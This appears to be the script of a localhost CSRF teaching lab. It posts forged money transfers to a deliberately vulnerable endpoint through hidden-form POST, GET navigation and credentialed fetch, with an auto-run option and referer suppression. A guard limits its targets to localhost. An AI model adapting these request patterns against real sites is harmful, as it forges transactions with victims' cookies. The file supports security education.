(function () {
  const ALLOWED_PREFIXES = [
    'http://localhost:5173/',
    'http://localhost:8080/',
  ];

  const params = new URLSearchParams(window.location.search);
  const vector = params.get('vector') || 'form-post';
  const targetUrl = params.get('targetUrl') || 'http://localhost:5173/api/lab/vulnerable/transfer';
  const fromAccountNumber = params.get('fromAccountNumber') || 'ACC-ALICE-001';
  const toAccountNumber = params.get('toAccountNumber') || 'ACC-MALLORY-001';
  const amount = params.get('amount') || '250.00';
  const noReferrer = params.get('noReferrer') === 'true';
  const autoRun = params.get('autoRun') === 'true';
  const contentType = params.get('contentType') || 'application/x-www-form-urlencoded';
  const returnOrigin = params.get('returnOrigin') || 'http://localhost:5173';

  let lang = params.get('lang') === 'vi'
    ? 'vi'
    : params.get('lang') === 'en'
      ? 'en'
      : (navigator.language || '').toLowerCase().startsWith('vi')
        ? 'vi'
        : 'en';

  const t = (en, vi) => (lang === 'vi' ? vi : en);

  const bannerEl = document.getElementById('banner-text');
  const titleEl = document.getElementById('page-title');
  const subtitleEl = document.getElementById('page-subtitle');
  const paramsHeadingEl = document.getElementById('params-heading');
  const logHeadingEl = document.getElementById('log-heading');
  const summaryEl = document.getElementById('param-summary');
  const logEl = document.getElementById('result-log');
  const executeBtn = document.getElementById('execute-btn');
  const returnBtn = document.getElementById('return-btn');
  const btnVi = document.getElementById('lang-vi');
  const btnEn = document.getElementById('lang-en');

  if (ALLOWED_PREFIXES.some((p) => returnOrigin.startsWith(p.slice(0, -1)))) {
    returnBtn.href = `${returnOrigin.replace(/\/$/, '')}/attack-lab`;
  }

  function renderCopy() {
    document.documentElement.lang = lang;
    bannerEl.textContent = t(
      'ISOLATED LOCAL CROSS-SITE ORIGIN: http://127.0.0.1:5174 — EDUCATIONAL LAB USE ONLY',
      'NGUỒN CROSS-SITE CÔ LẬP CỤC BỘ: http://127.0.0.1:5174 — CHỈ DÙNG HỌC TẬP',
    );
    titleEl.textContent = t(
      'Simulated Untrusted Third-Party Site',
      'Trang Web Bên Thứ Ba Không Đáng Tin Cậy (Mô phỏng Hacker)',
    );
    subtitleEl.innerHTML = t(
      'This page operates on <code>http://127.0.0.1:5174</code>, which browsers treat as <strong>cross-site</strong> relative to <code>http://localhost:5173</code>. Non-localhost target URLs are strictly blocked.',
      'Trang này chạy tại <code>http://127.0.0.1:5174</code> nên trình duyệt xem là <strong>cross-site</strong> so với <code>http://localhost:5173</code>. Mọi URL ngoài localhost đều bị chặn cứng.',
    );
    paramsHeadingEl.textContent = t('Loaded Attack Parameters', 'Tham số tấn công đã nạp');
    logHeadingEl.textContent = t('Execution Log', 'Nhật ký thực thi');
    executeBtn.textContent = t('Execute Cross-Site Request', 'Thực thi Request Xuyên Trang');
    returnBtn.textContent = t('Return to Attack Lab', 'Quay lại Phòng tấn công');
    if (logEl.dataset.pristine !== 'false') {
      logEl.textContent = t('Ready. Waiting for execution...', 'Sẵn sàng. Đang chờ kích hoạt...');
    }

    btnVi.style.borderColor = lang === 'vi' ? '#3b82f6' : '';
    btnVi.style.color = lang === 'vi' ? '#ffffff' : '';
    btnEn.style.borderColor = lang === 'en' ? '#3b82f6' : '';
    btnEn.style.color = lang === 'en' ? '#ffffff' : '';

    const rows = [
      [t('Origin (Attacker)', 'Nguồn (Hacker)'), window.location.origin],
      [t('Attack Vector', 'Vector tấn công'), vector],
      [t('Target URL', 'URL mục tiêu'), targetUrl],
      [t('From Account', 'Từ tài khoản'), fromAccountNumber],
      [t('To Account', 'Đến tài khoản'), toAccountNumber],
      [t('Amount', 'Số tiền'), amount],
      [t('No-Referrer Meta', 'Ẩn Referer'), String(noReferrer)],
    ];
    summaryEl.innerHTML = rows
      .map(([k, v]) => `<dt>${k}</dt><dd>${String(v).replace(/</g, '&lt;')}</dd>`)
      .join('');
  }

  btnVi.addEventListener('click', () => { lang = 'vi'; renderCopy(); });
  btnEn.addEventListener('click', () => { lang = 'en'; renderCopy(); });

  function isAllowedTarget(url) {
    return ALLOWED_PREFIXES.some((prefix) => url.startsWith(prefix));
  }

  function appendLog(line) {
    logEl.dataset.pristine = 'false';
    logEl.textContent += `\n${line}`;
  }

  if (noReferrer) {
    const meta = document.createElement('meta');
    meta.name = 'referrer';
    meta.content = 'no-referrer';
    document.head.appendChild(meta);
  }

  renderCopy();

  async function executeAttack() {
    logEl.dataset.pristine = 'false';
    if (!isAllowedTarget(targetUrl)) {
      logEl.textContent = t(
        `BLOCKED BY SAFETY GUARD: Target URL "${targetUrl}" is outside http://localhost:5173/ or http://localhost:8080/.`,
        `BỊ CHẶN BỞI BỘ LỌC AN TOÀN: URL "${targetUrl}" nằm ngoài phạm vi http://localhost:5173/ hoặc http://localhost:8080/.`,
      );
      return;
    }

    logEl.textContent = `[${new Date().toISOString()}] ${t('Executing vector', 'Đang chạy vector')} "${vector}" ${t('from', 'từ')} ${window.location.origin} -> ${targetUrl}`;

    if (vector === 'form-post') {
      const form = document.createElement('form');
      form.method = 'POST';
      form.action = targetUrl;
      form.enctype = contentType === 'multipart/form-data'
        ? 'multipart/form-data'
        : contentType === 'text/plain'
          ? 'text/plain'
          : 'application/x-www-form-urlencoded';

      const fields = {
        fromAccountNumber,
        toAccountNumber,
        amount,
        note: 'Simulated cross-site HTML form CSRF',
      };
      for (const [name, value] of Object.entries(fields)) {
        const input = document.createElement('input');
        input.type = 'hidden';
        input.name = name;
        input.value = value;
        form.appendChild(input);
      }
      document.body.appendChild(form);
      appendLog(
        t(
          'Submitting top-level HTML <form> POST (browser navigates and attaches cookies per SameSite)...',
          'Đang gửi HTML <form> POST cấp cao nhất (trình duyệt điều hướng và gắn cookie tùy theo SameSite)...',
        ),
      );
      form.submit();
      return;
    }

    if (vector === 'get-nav') {
      const qs = new URLSearchParams({
        fromAccountNumber,
        toAccountNumber,
        amount,
        note: 'Simulated cross-site top-level GET CSRF',
      }).toString();
      appendLog(
        t(
          'Navigating top-level window via GET (demonstrates SameSite=Lax GET attachment)...',
          'Đang chuyển hướng cửa sổ bằng GET (chứng minh SameSite=Lax vẫn gửi cookie cho GET xuyên trang)...',
        ),
      );
      window.location.assign(`${targetUrl}?${qs}`);
      return;
    }

    if (vector === 'fetch-simple') {
      const body = new URLSearchParams({
        fromAccountNumber,
        toAccountNumber,
        amount,
        note: 'Simulated CORS-safelisted simple fetch() CSRF',
      }).toString();
      try {
        const response = await fetch(targetUrl, {
          method: 'POST',
          credentials: 'include',
          headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
          body,
        });
        const text = await response.text();
        appendLog(`HTTP ${response.status}: ${text}`);
      } catch (err) {
        appendLog(
          t(
            `CORS blocked reading response in JS (${err.message}), BUT simple POST did NOT trigger OPTIONS preflight! Check Attack Lab / Request Inspector to confirm whether server executed the transfer.`,
            `CORS đã chặn JS đọc response (${err.message}), NHƯNG simple POST không gửi OPTIONS preflight! Hãy kiểm tra Attack Lab / Request Inspector để xem server đã thực thi chuyển tiền hay chưa.`,
          ),
        );
      }
      return;
    }

    if (vector === 'fetch-preflight') {
      try {
        const response = await fetch(targetUrl, {
          method: 'POST',
          credentials: 'include',
          headers: {
            'Content-Type': 'application/json',
            'X-Attack-Trigger': 'preflight-test',
          },
          body: JSON.stringify({
            fromAccountNumber,
            toAccountNumber,
            amount,
            note: 'Simulated preflighted JSON fetch() request',
          }),
        });
        appendLog(`HTTP ${response.status}`);
      } catch (err) {
        appendLog(
          t(
            `Blocked by CORS OPTIONS preflight (${err.message}). Non-simple JSON/custom-header requests cannot execute cross-origin without explicit server CORS approval.`,
            `Đã bị chặn bởi CORS OPTIONS preflight (${err.message}). Request JSON/custom-header xuyên nguồn không thể thực thi nếu server không cấp phép CORS.`,
          ),
        );
      }
    }
  }

  executeBtn.addEventListener('click', executeAttack);
  if (autoRun) {
    setTimeout(executeAttack, 150);
  }
})();
